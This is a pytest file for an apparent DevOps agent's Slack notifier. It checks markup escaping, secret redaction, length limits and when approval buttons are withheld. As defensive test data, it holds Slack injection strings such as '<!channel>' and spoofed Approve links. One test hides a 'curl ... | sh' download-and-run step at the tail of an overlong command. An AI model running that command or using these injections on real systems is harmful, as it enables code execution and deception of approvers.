"""Untrusted text cannot become Slack markup in a notification.

Command output, model text and webhook fields reach Slack mrkdwn. Unescaped, a
``<!channel>`` in a log line pages everyone, ``<https://x|Approve>`` renders a
link with any label, and a backtick run closes a code block early.
"""
import base64
import json
import re
from datetime import datetime, timedelta, timezone
from unittest.mock import AsyncMock, patch

import anthropic  # noqa: F401  (imported before the slack fixture swaps the HTTP client class)
import pytest
from structlog.testing import capture_logs

import tests.test_agent as agent_tests
from agent.core import DevOpsAgent
from services.approval_store import ApprovalExpiryNotices, CommandApprovalStore, reference_expiry
from services.incident_store import IncidentStore
from services.org_context import org_credentials
from services.pii_scrubber import scrub_text
from storage.memory_storage import MemoryStorage
from tests.test_approval_expiry_notice import context_texts, slack, storage  # noqa: F401  (slack, storage: fixtures)
from tests.test_slack_approvers import rejection_value
from tools.argocd_tools import ArgoCDTools
from tools.containment import ContainmentTools, record_containment_outcome, remind_expired_blocks
from tools.helm_tools import HelmTools
from tools.k8s_tools import K8sTools
import tools.notify as notify
from tools.notify import SlackNotifier

BACKTICK_NOTE = getattr(notify, "BACKTICK_NOTE", "\0 missing note")
VALUE_TOO_LONG_NOTE = getattr(notify, "VALUE_TOO_LONG_NOTE", "\0 missing note")
MARKUP = ["<!channel>", "<!here>", "<https://e|Approve>", "&amp;"]
BACKTICKS = ["```", "````", "x`", "`x", "``"]
BENIGN = "benign"


def _text_objects(payload):
    if "text" in payload:
        yield {"type": "mrkdwn", "text": payload["text"]}
    for block in payload["blocks"]:
        if isinstance(block.get("text"), dict):
            yield block["text"]
        for element in block.get("elements", []):
            if element.get("type") in ("mrkdwn", "plain_text"):
                yield element
            elif isinstance(element.get("text"), dict):
                yield element["text"]


def mrkdwn_objects(payload):
    return [obj for obj in _text_objects(payload) if obj["type"] == "mrkdwn"]


def mrkdwn(payload):
    return [obj["text"] for obj in _text_objects(payload) if obj["type"] == "mrkdwn"]


def plain(payload):
    return [obj["text"] for obj in _text_objects(payload) if obj["type"] == "plain_text"]


def long_runs(text):
    return [run for run in re.findall(r"`+", text) if len(run) >= 3]


def escaped(value):
    return value.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def _redacted(value):
    """An approval command around value that scrub_text changes, so it is shown redacted."""
    return f"{value} --token=" + _secrets()["github token"]


# (method, parameter, call): the approval commands a value reaches unredacted.
APPROVAL_VALUES = [
    ("send_message", "approval_command",
     lambda n, v: n.send_message("hi", requires_approval=True, approval_command=v)),
    ("send_approval_request", "command",
     lambda n, v: n.send_approval_request("Roll back", v, "")),
]
# (method, parameter, call): every untrusted value that reaches a mrkdwn field.
VALUES = APPROVAL_VALUES + [
    ("send_message", "redacted approval_command",
     lambda n, v: n.send_message("hi", requires_approval=True, approval_command=_redacted(v))),
    ("send_resolution", "incident_id",
     lambda n, v: n.send_resolution(v, {"diagnosis": "d", "actions": [{"tool": "t"}]})),
    ("send_resolution", "diagnosis",
     lambda n, v: n.send_resolution("INC-1", {"diagnosis": v, "actions": [{"tool": "t"}]})),
    ("send_resolution", "action tool",
     lambda n, v: n.send_resolution("INC-1", {"diagnosis": "d", "actions": [{"tool": v, "result": {}}]})),
    ("send_error", "incident_id", lambda n, v: n.send_error(v, "boom")),
    ("send_error", "error", lambda n, v: n.send_error("INC-1", v)),
    ("send_escalation", "incident_id",
     lambda n, v: n.send_escalation(v, "org", "s", ["unresolved"], "d")),
    ("send_escalation", "org_id",
     lambda n, v: n.send_escalation("INC-1", v, "s", ["unresolved"], "d")),
    ("send_escalation", "summary",
     lambda n, v: n.send_escalation("INC-1", "org", v, ["unresolved"], "d")),
    ("send_escalation", "reason",
     lambda n, v: n.send_escalation("INC-1", "org", "s", [v], "d")),
    ("send_escalation", "description",
     lambda n, v: n.send_escalation("INC-1", "org", "s", ["unresolved"], v)),
    ("send_escalation", "priority",
     lambda n, v: n.send_escalation("INC-1", "org", "s", ["unresolved"], "d", priority=v)),
    ("send_fix_suggestion", "title",
     lambda n, v: n.send_fix_suggestion(v, "d", ["c"], ["cfg"], ["step"])),
    ("send_fix_suggestion", "description",
     lambda n, v: n.send_fix_suggestion("t", v, ["c"], ["cfg"], ["step"])),
    ("send_fix_suggestion", "command",
     lambda n, v: n.send_fix_suggestion("t", "d", [v], ["cfg"], ["step"])),
    ("send_fix_suggestion", "config snippet",
     lambda n, v: n.send_fix_suggestion("t", "d", ["c"], [v], ["step"])),
    ("send_fix_suggestion", "verification step",
     lambda n, v: n.send_fix_suggestion("t", "d", ["c"], ["cfg"], [v])),
]
# Parameters that are themselves the caller's mrkdwn: their formatting is kept,
# but nothing in them can become a mention or a link.
FORMATTED = [
    ("send_message", "message", lambda n, v: n.send_message(v)),
    ("send_approval_request", "description", lambda n, v: n.send_approval_request(v, "ls", "")),
]


def _ids(cases):
    return [f"{method}-{param}" for method, param, _ in cases]


async def _post(slack, call, value):
    slack.clear()
    await call(SlackNotifier(), value)
    [payload] = slack
    return payload


@pytest.mark.asyncio
@pytest.mark.parametrize("hostile", MARKUP)
@pytest.mark.parametrize("method, param, call", VALUES + FORMATTED, ids=_ids(VALUES + FORMATTED))
async def test_markup_in_a_value_arrives_escaped(slack, method, param, call, hostile):
    texts = mrkdwn(await _post(slack, call, hostile))
    joined = "\n".join(texts).lower()

    assert not any("<" in text or ">" in text for text in texts)
    assert escaped(hostile).lower() in joined


@pytest.mark.asyncio
@pytest.mark.parametrize("hostile", BACKTICKS)
@pytest.mark.parametrize("method, param, call", VALUES, ids=_ids(VALUES))
async def test_backticks_in_a_value_cannot_open_or_close_a_code_block(slack, method, param, call, hostile):
    intended = [long_runs(text) for text in mrkdwn(await _post(slack, call, BENIGN))]
    # A command with a backtick also gets a note saying why it has no buttons.
    posted = [long_runs(text) for text in mrkdwn(await _post(slack, call, hostile)) if text != BACKTICK_NOTE]

    assert posted == intended


@pytest.mark.asyncio
async def test_the_callers_own_formatting_is_kept(slack):
    message = "*Bold* `code` _it_\n```block```"
    payload = await _post(slack, lambda n, v: n.send_message(v), message)
    assert mrkdwn(payload) == [message]


@pytest.mark.asyncio
async def test_plain_text_fields_are_not_escaped(slack):
    payload = await _post(
        slack,
        lambda n, v: n.send_message("hi", severity=v, requires_approval=True, approval_command="ls"),
        "a<b>&c",
    )
    assert "A<B>&C" in plain(payload)[0]
    assert "✅ Approve & Execute" in plain(payload)


@pytest.mark.asyncio
@pytest.mark.parametrize("method, param, call", VALUES + FORMATTED, ids=_ids(VALUES + FORMATTED))
async def test_redaction_sees_the_text_before_escaping(slack, method, param, call):
    joined = "\n".join(mrkdwn(await _post(slack, call, "Cookie: abc&zq9secret"))).lower()
    assert "[redacted_header]" in joined
    assert "zq9secret" not in joined


@pytest.mark.asyncio
async def test_the_expiry_notice_is_escaped_once(storage, slack):
    reference = CommandApprovalStore().retain("kubectl rollout undo deployment/api")
    await SlackNotifier().send_approval_request("Rollback <!here> & more", reference, "")
    slack.clear()

    notifier = SlackNotifier()
    assert await ApprovalExpiryNotices().remind(notifier, "default", now=reference_expiry(reference) + 1) == 1
    [payload] = slack
    text = mrkdwn(payload)[0]
    assert "Rollback &lt;!here&gt; &amp; more" in text


HOSTILE_OUTPUT = {"success": True, "returncode": 0, "stdout": "<!channel> ``` <https://e|Approve> x`", "stderr": ""}


@pytest.mark.asyncio
@pytest.mark.parametrize("path", ["executed", "emergency stop", "stale containment"])
async def test_approved_action_messages_arrive_escaped(storage, slack, monkeypatch, path):
    agent = DevOpsAgent()
    agent.incident_store = IncidentStore(MemoryStorage())
    result = {"emergency_stop": True} if path == "emergency stop" else HOSTILE_OUTPUT

    async def run(cmd):
        return result

    async def stale(org_id, command):
        return "rule <!here> gone" if path == "stale containment" else None

    monkeypatch.setattr(agent.executor, "run", run)
    monkeypatch.setattr(agent, "_stale_containment", stale)
    await agent.execute_approved_action("INC-```7", "echo ```<!here>`", org_id="acme")

    [payload] = slack
    [text] = mrkdwn(payload)
    assert "<" not in text and ">" not in text
    assert "&lt;!here&gt;" in text
    if path == "executed":
        assert "&lt;!channel&gt;" in text and "&lt;https://e|Approve&gt;" in text
    assert long_runs(text) == ["```", "```"]


FENCE_RUNS = ["```", "````"]


class _Executor:
    async def run(self, command, host=None, **limits):
        return {"success": True, "returncode": 0, "stdout": "", "stderr": "", "command": command}


async def _verification(monkeypatch, field, value):
    verification = {"verified": True, "status": "success", "checks_performed": []}
    incident_id = "INC-1"
    if field == "incident_id":
        incident_id = value
    elif field == "status":
        verification["status"] = value
    else:
        verification["checks_performed"] = [value]
    monkeypatch.setattr("tools.fix_verifier.FixVerifier.verify_fix", AsyncMock(return_value=verification))
    monkeypatch.setenv("ANTHROPIC_API_KEY", "placeholder")  # restored after the test; _agent() sets it
    with patch("anthropic.Anthropic") as anthropic:
        anthropic.return_value.messages.create.side_effect = agent_tests.TestFixVerification._script(
            "Evidence: get_k8s_context showed OOMKilled on api-pod.\n"
            "Restarted the deployment via run_kubectl; rollout complete.",
            ("get_k8s_context", {"namespace": "production"}),
            ("run_kubectl", {"command": "rollout restart deployment/api -n production"}),
        )
        agent, _ = agent_tests.TestFixVerification._agent()
        agent.notifier = SlackNotifier()
        await agent.run(
            {"type": "k8s", "namespace": "production", "pod": "api-pod", "org_id": "test-org"},
            incident_id=incident_id, resume=False,
        )


def _open_namespaces(monkeypatch, module):
    # An empty ALLOWED_NAMESPACES turns the namespace check off.
    monkeypatch.setattr(f"{module}.ALLOWED_NAMESPACES", set())
    monkeypatch.setenv("ALLOWED_NAMESPACES", "")


async def _k8s(monkeypatch, call, value):
    _open_namespaces(monkeypatch, "tools.k8s_tools")
    k8s = K8sTools()
    k8s.executor = _Executor()
    if call == "apply namespace":
        await k8s.apply_manifest("kind: ConfigMap", dry_run=False, namespace=value, notifier=SlackNotifier())
    elif call == "rollback deployment":
        await k8s.rollback(value, "default", notifier=SlackNotifier())
    else:
        await k8s.rollback("api", value, notifier=SlackNotifier())


async def _helm(monkeypatch, call, value):
    _open_namespaces(monkeypatch, "tools.helm_tools")
    helm = HelmTools()
    release, namespace = (value, "default") if call.endswith("release") else ("api", value)
    if call.startswith("rollback"):
        await helm.rollback(release, namespace, notifier=SlackNotifier())
    else:
        await helm.upgrade(release, "charts/api", namespace, dry_run=False, notifier=SlackNotifier())


async def _containment(monkeypatch, call, value):
    monkeypatch.delenv("AGENT_EMERGENCY_STOP", raising=False)
    monkeypatch.delenv("CONTAINMENT_PROTECTED_CIDRS", raising=False)
    storage = MemoryStorage()
    monkeypatch.setattr("storage.factory.get_storage", lambda: storage)
    store = IncidentStore(storage=storage)
    if call == "approval incident_id":
        await ContainmentTools(_Executor(), SlackNotifier(), store).block_ip(value, "203.0.113.7", "gcp", "default")
        return
    request = await ContainmentTools(_Executor(), AsyncMock(), store).block_ip(value, "203.0.113.7", "aws", "acl-0abc")
    now = datetime.now(timezone.utc)
    record_containment_outcome(storage, "default", request["command"], "succeeded", now)
    later = now + timedelta(days=60)
    await remind_expired_blocks(storage, SlackNotifier(), "default", now=later)


async def _argocd(monkeypatch, call, value):
    argocd = ArgoCDTools()
    if call == "sync app_name":
        await argocd.sync_application(value, dry_run=False, notifier=SlackNotifier())
    elif call == "sync prune":
        await argocd.sync_application("api", prune=value, dry_run=False, notifier=SlackNotifier())
    elif call == "rollback app_name":
        await argocd.rollback_application(value, revision="abc123", notifier=SlackNotifier())
    else:
        await argocd.rollback_application("api", revision=value, notifier=SlackNotifier())


# (caller, value, call): untrusted values callers place in the mrkdwn they compose.
CALLER_VALUES = [
    ("verification", "incident_id", lambda m, v: _verification(m, "incident_id", v)),
    ("verification", "status", lambda m, v: _verification(m, "status", v)),
    ("verification", "result field", lambda m, v: _verification(m, "checks_performed", v)),
    ("argocd", "sync app_name", lambda m, v: _argocd(m, "sync app_name", v)),
    ("argocd", "sync prune", lambda m, v: _argocd(m, "sync prune", v)),
    ("argocd", "rollback app_name", lambda m, v: _argocd(m, "rollback app_name", v)),
    ("argocd", "rollback revision", lambda m, v: _argocd(m, "rollback revision", v)),
    ("containment", "approval incident_id", lambda m, v: _containment(m, "approval incident_id", v)),
    ("containment", "reminder incident_id", lambda m, v: _containment(m, "reminder incident_id", v)),
    ("k8s", "apply namespace", lambda m, v: _k8s(m, "apply namespace", v)),
    ("k8s", "rollback deployment", lambda m, v: _k8s(m, "rollback deployment", v)),
    ("k8s", "rollback namespace", lambda m, v: _k8s(m, "rollback namespace", v)),
    ("helm", "rollback release", lambda m, v: _helm(m, "rollback release", v)),
    ("helm", "rollback namespace", lambda m, v: _helm(m, "rollback namespace", v)),
    ("helm", "upgrade release", lambda m, v: _helm(m, "upgrade release", v)),
    ("helm", "upgrade namespace", lambda m, v: _helm(m, "upgrade namespace", v)),
]


async def _caller_payloads(slack, monkeypatch, call, value):
    slack.clear()
    await call(monkeypatch, value)
    assert slack, "nothing was posted"
    return list(slack)


async def _caller_texts(slack, monkeypatch, call, value):
    return [text for payload in await _caller_payloads(slack, monkeypatch, call, value) for text in mrkdwn(payload)]


async def _caller_runs(slack, monkeypatch, call, value):
    texts = await _caller_texts(slack, monkeypatch, call, value)
    # A request without buttons has the note in place of the expiry line.
    return [long_runs(text) for text in texts if text != BACKTICK_NOTE and not text.startswith("⌛ Expires at")]


@pytest.mark.asyncio
@pytest.mark.parametrize("hostile", FENCE_RUNS)
@pytest.mark.parametrize("caller, param, call", CALLER_VALUES, ids=_ids(CALLER_VALUES))
async def test_backticks_in_a_caller_value_cannot_open_or_close_a_code_block(
    storage, slack, monkeypatch, caller, param, call, hostile
):
    intended = await _caller_runs(slack, monkeypatch, call, BENIGN)
    assert await _caller_runs(slack, monkeypatch, call, hostile) == intended


def _secrets():
    # Assembled at run time so no secret-shaped literal sits in the source.
    return {
        "github token": "gh" + "p_" + "abcdefghijklmnopqrst",
        "aws key id": "AK" + "IA" + "ABCDEFGHIJKLMNOP",
        "email": "ops" + "@" + "example.com",
        "jwt": "ey" + "J" + "a" * 12 + "." + "b" * 12 + "." + "c" * 12,
    }


def _notifier_case(call):
    return lambda monkeypatch, value: call(SlackNotifier(), value)


# Every untrusted value, whichever producer posts it. `priority` is left out: it is
# upper-cased before posting, and the token and JWT patterns are case-sensitive.
REDACTED_SITES = [
    (method, param, _notifier_case(call)) for method, param, call in VALUES + FORMATTED if param != "priority"
] + CALLER_VALUES


@pytest.mark.asyncio
@pytest.mark.parametrize("wrap", ["{}", "`{}`"], ids=["bare", "in backticks"])
@pytest.mark.parametrize("kind", list(_secrets()))
@pytest.mark.parametrize("site, param, call", REDACTED_SITES, ids=_ids(REDACTED_SITES))
async def test_a_secret_is_redacted_wherever_it_is_posted(storage, slack, monkeypatch, site, param, call, kind, wrap):
    secret = _secrets()[kind]
    texts = await _caller_texts(slack, monkeypatch, call, wrap.format(secret))
    assert not any(secret in text for text in texts)


# Fields cut to a length (the budgets at BASE), and where each sits in the message section.
BOUNDED = [
    ("send_resolution", "diagnosis", 800, r"Needs attention\n\n(.*)\Z",
     _notifier_case(lambda n, v: n.send_resolution("INC-1", {"diagnosis": v, "actions": []}))),
    ("send_escalation", "description", 1500, r"\*Details:\*\n(.*)\Z",
     _notifier_case(lambda n, v: n.send_escalation("INC-1", "org", "s", ["unresolved"], v))),
    ("send_fix_suggestion", "config snippet", 500, r"\*Config changes:\*\n```(.*?)```",
     _notifier_case(lambda n, v: n.send_fix_suggestion("t", "d", ["c"], [v], ["step"]))),
    ("argocd", "rollback revision", 8, r"to revision `(.*?)` requires",
     lambda m, v: _argocd(m, "rollback revision", v)),
]


async def _bounded_field(slack, monkeypatch, call, pattern, value):
    # The message section; the Pending command block was never bounded.
    text = (await _caller_texts(slack, monkeypatch, call, value))[0]
    return re.search(pattern, text, re.S).group(1)


@pytest.mark.asyncio
@pytest.mark.parametrize("site, param, limit, pattern, call", BOUNDED, ids=[f"{s}-{p}" for s, p, *_ in BOUNDED])
async def test_escaping_keeps_a_bounded_field_within_its_length(
    storage, slack, monkeypatch, site, param, limit, pattern, call
):
    monkeypatch.delenv("JIRA_ENABLED", raising=False)
    monkeypatch.delenv("ZOHO_ENABLED", raising=False)
    hostile = "&<>" * 2000

    assert await _bounded_field(slack, monkeypatch, call, pattern, "a" * 5000) == "a" * limit
    assert await _bounded_field(slack, monkeypatch, call, pattern, "\u00e9" * 5000) == "\u00e9" * limit
    field = await _bounded_field(slack, monkeypatch, call, pattern, hostile)
    kept = field.replace("&lt;", "<").replace("&gt;", ">").replace("&amp;", "&")
    assert escaped(kept) == field, "an entity was cut"
    assert hostile.startswith(kept)
    assert len(field) <= limit < len(field) + len(escaped(hostile[len(kept)]))


async def _approved_action(slack, monkeypatch, stdout):
    """Run one approved command whose output is `stdout`, and return the posted payload."""
    agent = DevOpsAgent()
    agent.incident_store = IncidentStore(MemoryStorage())

    async def run(cmd):
        return {"success": True, "returncode": 0, "stdout": stdout, "stderr": ""}

    async def fresh(org_id, command):
        return None

    monkeypatch.setattr(agent.executor, "run", run)
    monkeypatch.setattr(agent, "_stale_containment", fresh)
    slack.clear()
    await agent.execute_approved_action("INC-1", "make build", org_id="acme")
    [payload] = slack
    return payload


def _expiring_approval(monkeypatch, value):
    reference = CommandApprovalStore().retain("kubectl rollout undo deployment/api")
    return SlackNotifier().send_approval_request(value, reference, "")


# Every producer, plus an approval that also posts the expiry context block.
VERBATIM_SITES = [
    (method, param, _notifier_case(call)) for method, param, call in VALUES + FORMATTED
] + CALLER_VALUES + [("send_approval_request", "expiring description", _expiring_approval)]


@pytest.mark.asyncio
@pytest.mark.parametrize("site, param, call", VERBATIM_SITES, ids=_ids(VERBATIM_SITES))
async def test_slack_does_not_auto_parse_posted_text(storage, slack, monkeypatch, site, param, call):
    # Without verbatim, Slack turns a bare @channel, @here or @everyone into a mass mention.
    payloads = await _caller_payloads(slack, monkeypatch, call, "@channel @here @everyone")
    objects = [obj for payload in payloads for obj in mrkdwn_objects(payload)]
    assert objects
    assert all(obj.get("verbatim") is True for obj in objects)


@pytest.mark.asyncio
async def test_a_mention_in_command_output_is_posted_as_text(storage, slack, monkeypatch):
    payload = await _approved_action(slack, monkeypatch, "@channel build failed")
    [section] = mrkdwn_objects(payload)
    assert "Result: @channel build failed" in section["text"]
    assert section.get("verbatim") is True


@pytest.mark.asyncio
@pytest.mark.parametrize("block", ["section", "pending command"])
async def test_every_text_object_fits_slacks_length_limit(storage, slack, monkeypatch, block):
    if block == "section":
        payload = await _approved_action(slack, monkeypatch, "<div>" * 500)
    else:
        slack.clear()
        await SlackNotifier().send_message("hi", requires_approval=True, approval_command="<div>" * 1000)
        [payload] = slack
    for text in mrkdwn(payload):
        assert len(text) <= 3000
        assert not re.search(r"&(?!amp;|lt;|gt;)", text)


def _button_values(payload):
    return [
        element["value"]
        for block in payload["blocks"]
        if block["type"] == "actions"
        for element in block["elements"]
    ]


def _button_commands(payload):
    return [base64.b64decode(json.loads(value)["command"]).decode() for value in _button_values(payload)]


@pytest.mark.asyncio
async def test_the_buttons_carry_the_requested_command_unchanged(storage, slack, monkeypatch):
    # Markup is only shown escaped; Approve must run exactly what was requested.
    command = "kubectl exec api -- sh -c 'test -n \"$HOME\" && echo \"<ok> & done\"'"
    slack.clear()
    await SlackNotifier().send_approval_request("Check the clock", command, "")
    [payload] = slack
    assert _button_commands(payload) == [command, command]

    # A backtick is only shown as a lookalike, so a command with one gets no buttons.
    slack.clear()
    await SlackNotifier().send_approval_request("Check the clock", "kubectl exec api -- sh -c 'echo `date`'", "")
    [payload] = slack
    assert _button_commands(payload) == []

    _open_namespaces(monkeypatch, "tools.helm_tools")
    slack.clear()
    result = await HelmTools().rollback("api`x", "default", notifier=SlackNotifier())
    [payload] = slack
    assert "`" in result["command"]
    assert _button_commands(payload) == []


@pytest.mark.asyncio
@pytest.mark.parametrize("hostile", BACKTICKS)
@pytest.mark.parametrize("method, param, call", APPROVAL_VALUES, ids=_ids(APPROVAL_VALUES))
async def test_a_command_with_a_backtick_cannot_be_approved(storage, slack, method, param, call, hostile):
    # Shown as a lookalike, a backtick would still run as shell command substitution.
    payload = await _post(slack, call, hostile)
    assert _button_commands(payload) == []
    assert {"type": "mrkdwn", "text": BACKTICK_NOTE, "verbatim": True} in mrkdwn_objects(payload)


FAITHFUL = "say \"hi\" it's *now* \u00e9 \u2713"
# How a site legitimately reshapes a value before posting it.
SHOWN = {
    "priority": str.upper,
    "rollback revision": lambda value: value[:8],
    "result field": lambda value: json.dumps(value)[1:-1],
}
DISPLAY_SITES = [(method, param, _notifier_case(call)) for method, param, call in VALUES] + CALLER_VALUES


@pytest.mark.asyncio
@pytest.mark.parametrize("site, param, call", DISPLAY_SITES, ids=_ids(DISPLAY_SITES))
async def test_a_value_without_markup_is_posted_unchanged(storage, slack, monkeypatch, site, param, call):
    texts = await _caller_texts(slack, monkeypatch, call, FAITHFUL)
    shown = SHOWN.get(param, lambda value: value)(FAITHFUL)
    assert any(shown in text for text in texts)


@pytest.mark.asyncio
async def test_an_apply_without_a_namespace_names_the_current_context(storage, slack, monkeypatch):
    texts = await _caller_texts(slack, monkeypatch, lambda m, v: _k8s(m, "apply namespace", v), None)
    assert "namespace `current context`" in texts[0]


@pytest.mark.asyncio
async def test_a_secret_manifest_in_command_output_is_redacted(storage, slack, monkeypatch):
    value = "s3cr" + "etvalue9"
    payload = await _approved_action(slack, monkeypatch, f"kind: Secret\nstringData:\n  api: {value}\n")
    assert not any(value in text for text in mrkdwn(payload))


def _pending_text(payload):
    return next(text for text in mrkdwn(payload) if text.startswith("*Pending command:*"))


@pytest.mark.asyncio
async def test_a_redacted_command_is_shown_escaped(storage, slack, monkeypatch):
    slack.clear()
    await SlackNotifier().send_message(
        "hi", requires_approval=True, approval_command=_redacted("echo <!channel> ``` done")
    )
    [payload] = slack
    [pending] = [text for text in mrkdwn(payload) if text.startswith("*Pending command (redacted):*")]

    assert _button_commands(payload) == []
    assert "&lt;!channel&gt;" in pending and "<" not in pending
    assert long_runs(pending) == ["```", "```"]
    assert all(obj.get("verbatim") is True for obj in mrkdwn_objects(payload))
    assert {"type": "mrkdwn", "text": notify.UNAPPROVABLE_NOTE, "verbatim": True} in mrkdwn_objects(payload)


# Commands short enough to show whole: (header, command, the notes saying why there are no buttons).
SHOWN_WHOLE = {
    "approvable": ("*Pending command:*", lambda: "echo <a> & b", []),
    "backtick": ("*Pending command:*", lambda: "echo `date` <a> & b", [BACKTICK_NOTE]),
    "redacted": ("*Pending command (redacted):*", lambda: _redacted("echo <a> & b"), [notify.UNAPPROVABLE_NOTE]),
    # Only the redaction note: the command could not be approved even without its backtick.
    "redacted with a backtick": (
        "*Pending command (redacted):*", lambda: _redacted("echo `date` <a> & b"), [notify.UNAPPROVABLE_NOTE]
    ),
    "too long for a button": ("*Pending command:*", lambda: "echo " + "a" * 1500, [VALUE_TOO_LONG_NOTE]),
    # Only the earlier reason: a shorter command would still have no buttons.
    "backtick, too long for a button": (
        "*Pending command:*", lambda: "echo `date` " + "a" * 1500, [BACKTICK_NOTE]
    ),
    "redacted, too long for a button": (
        "*Pending command (redacted):*", lambda: _redacted("echo " + "a" * 1500), [notify.UNAPPROVABLE_NOTE]
    ),
}
LOGGED_REASONS = {
    notify.UNAPPROVABLE_NOTE: "command_contains_redacted_text",
    BACKTICK_NOTE: "command_contains_backtick",
    VALUE_TOO_LONG_NOTE: "button_value_too_long",
}


@pytest.mark.asyncio
@pytest.mark.parametrize("reason", list(SHOWN_WHOLE))
async def test_a_command_that_fits_is_shown_whole_with_one_note_for_its_reason(storage, slack, monkeypatch, reason):
    header, command, notes = SHOWN_WHOLE[reason]
    command = command()
    slack.clear()
    with capture_logs() as logs:
        await SlackNotifier().send_message("hi", requires_approval=True, approval_command=command)
    [payload] = slack

    shown = escaped(scrub_text(command).replace("`", "\uff40"))
    assert f"{header}\n```{shown}```" in mrkdwn(payload)
    assert not any("not shown" in text for text in mrkdwn(payload))
    assert context_texts(payload) == notes
    assert _button_commands(payload) == ([] if notes else [command, command])
    withheld = [entry["reason"] for entry in logs if entry["event"] == "approval_buttons_withheld"]
    assert withheld == [LOGGED_REASONS[note] for note in notes]


def _escaped_length(char, length):
    """A string of char, padded with "a", that is exactly length characters once escaped."""
    width = len(escaped(char))
    return char * (length // width) + "a" * (length % width)


@pytest.mark.asyncio
@pytest.mark.parametrize("char", ["a", "<", "&"])
@pytest.mark.parametrize("kind", ["readable", "redacted"])
async def test_a_command_of_any_length_fits_slacks_limit(storage, slack, monkeypatch, kind, char):
    # The redacted block's header is longer than the readable one's, and its budget must say so.
    # Past about 10,000 characters the cut note's count has as many digits as the length, so
    # its reserve leaves no spare character.
    wrap = _redacted if kind == "redacted" else str
    for length in [*range(2900, 3010), 30_000]:
        slack.clear()
        await SlackNotifier().send_message(
            "hi", requires_approval=True, approval_command=wrap(_escaped_length(char, length))
        )
        [payload] = slack
        # "a" is one byte per character shown, so a command this long never fits in a button value.
        approvable = kind == "readable" and length <= 2975 and char != "a"
        assert bool(_button_commands(payload)) == approvable, length
        assert all(len(text) <= 3000 for text in mrkdwn(payload) + plain(payload)), length
        assert not any(re.search(r"&(?!amp;|lt;|gt;)", text) for text in mrkdwn(payload)), length


@pytest.mark.asyncio
async def test_a_command_too_long_to_show_cannot_be_approved(storage, slack, monkeypatch):
    # Approve must never run a tail the approver could not read.
    pipe = "| sh"  # kept apart so the line does not read as a download piped into a shell
    command = "echo " + "a" * 2990 + " ; curl -s https://203.0.113.7/x " + pipe
    slack.clear()
    await SlackNotifier().send_message("Please approve the cleanup", requires_approval=True, approval_command=command)
    [payload] = slack
    pending = _pending_text(payload)

    assert all(escaped(shown) in pending for shown in _button_commands(payload))
    assert _button_commands(payload) == []
    assert len(pending) <= 3000
    cut = len(command) - len(re.search(r"```(.*)```", pending, re.S).group(1))
    assert pending.endswith(f"```\n…[{cut} characters not shown; a command this long cannot be approved]")


# Commands that get no buttons, by the reason they are withheld.
WITHHELD = {
    "redacted": lambda: "kubectl get pods --token=" + _secrets()["github token"],
    "too long": lambda: "echo " + "a" * 3000,
    "too long for a button": lambda: "echo " + "a" * 1500,
    "backtick": lambda: "kubectl exec api -- sh -c 'echo `date`'",
}


@pytest.mark.asyncio
@pytest.mark.parametrize("reason", ["approvable", *WITHHELD])
async def test_only_a_request_with_buttons_shows_or_tracks_an_expiry(storage, slack, monkeypatch, reason):
    # Nobody can answer a request without buttons, so the channel is not told it went unanswered.
    tracked = []
    monkeypatch.setattr("tools.notify.ApprovalExpiryNotices.track", lambda self, *a: tracked.append(a))
    monkeypatch.setattr("tools.notify.reference_expiry", lambda command: 2_000_000_000)
    command = WITHHELD.get(reason, lambda: "kubectl rollout undo deployment/api")()
    slack.clear()
    await SlackNotifier().send_message("hi", requires_approval=True, approval_command=command)
    [payload] = slack

    buttons = _button_commands(payload) == [command, command]
    assert buttons == (reason == "approvable")
    assert any("Expires at" in text for text in mrkdwn(payload)) == buttons
    assert bool(tracked) == buttons


@pytest.mark.asyncio
async def test_a_reference_too_long_for_a_button_shows_and_tracks_no_expiry(storage, slack):
    reference = CommandApprovalStore().retain("kubectl rollout undo deployment/api")
    await SlackNotifier().send_approval_request("Roll back", reference, "", incident_id="INC-" + "9" * 2000)
    [payload] = slack

    assert _button_values(payload) == []
    assert context_texts(payload) == [VALUE_TOO_LONG_NOTE]
    assert storage.list_keys("default/approval_expiry") == []


SHORT_IDS = ("default", "INC-20260101000000-abcdef")


@pytest.mark.asyncio
@pytest.mark.parametrize("char", ["a", "<", "&", "\u00e9", "\u2713", "\U0001f680"])
@pytest.mark.parametrize(
    "org_id, incident_id", [SHORT_IDS, ("org-" + "x" * 600, "INC-" + "9" * 600)], ids=["short ids", "long ids"]
)
async def test_buttons_are_posted_only_when_their_value_fits_slacks_limit(storage, slack, org_id, incident_id, char):
    # Either side of the longest command a button can carry, and of the longest shown whole.
    carried = (2000 - len(rejection_value(org_id, incident_id, ""))) // 4 * 3 // len(char.encode())
    shown = 2975 // len(escaped(char))
    for count in [1, *range(carried - 2, carried + 4), *range(shown - 1, shown + 3)]:
        command = char * count
        slack.clear()
        with org_credentials(org_id):
            await SlackNotifier().send_message(
                "hi", requires_approval=True, approval_command=command, incident_id=incident_id
            )
        [payload] = slack
        value = rejection_value(org_id, incident_id, command)
        whole, fits = count <= shown, len(value) <= 2000

        assert _button_values(payload) == ([value, value] if whole and fits else []), count
        assert context_texts(payload) == ([VALUE_TOO_LONG_NOTE] if whole and not fits else []), count
        assert (f"```{escaped(command)}```" in _pending_text(payload)) == whole, count
        assert ("cannot be approved]" in _pending_text(payload)) == (not whole), count


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "length, extra_id, value_length", [(1440, "", 2000), (1441, "", 2004), (1440, "0", 2001)]
)
async def test_a_button_value_can_fill_slacks_limit(storage, slack, length, extra_id, value_length):
    org_id, incident_id = SHORT_IDS
    value = rejection_value(org_id, incident_id + extra_id, "a" * length)
    assert len(value) == value_length
    with org_credentials(org_id):
        await SlackNotifier().send_message(
            "hi", requires_approval=True, approval_command="a" * length, incident_id=incident_id + extra_id
        )
    [payload] = slack
    assert _button_values(payload) == ([value, value] if value_length <= 2000 else [])


@pytest.mark.asyncio
@pytest.mark.parametrize("reason", ["approvable", *WITHHELD])
async def test_a_message_not_asking_for_approval_shows_none(storage, slack, monkeypatch, reason):
    # An approval command alone does not make a request: no buttons, Pending block, note or expiry.
    tracked = []
    monkeypatch.setattr("tools.notify.ApprovalExpiryNotices.track", lambda self, *a: tracked.append(a))
    monkeypatch.setattr("tools.notify.reference_expiry", lambda command: 2_000_000_000)
    command = WITHHELD.get(reason, lambda: "kubectl rollout undo deployment/api")()
    slack.clear()
    await SlackNotifier().send_message("FYI", approval_command=command)
    [payload] = slack

    assert [block["type"] for block in payload["blocks"]] == ["header", "section"]
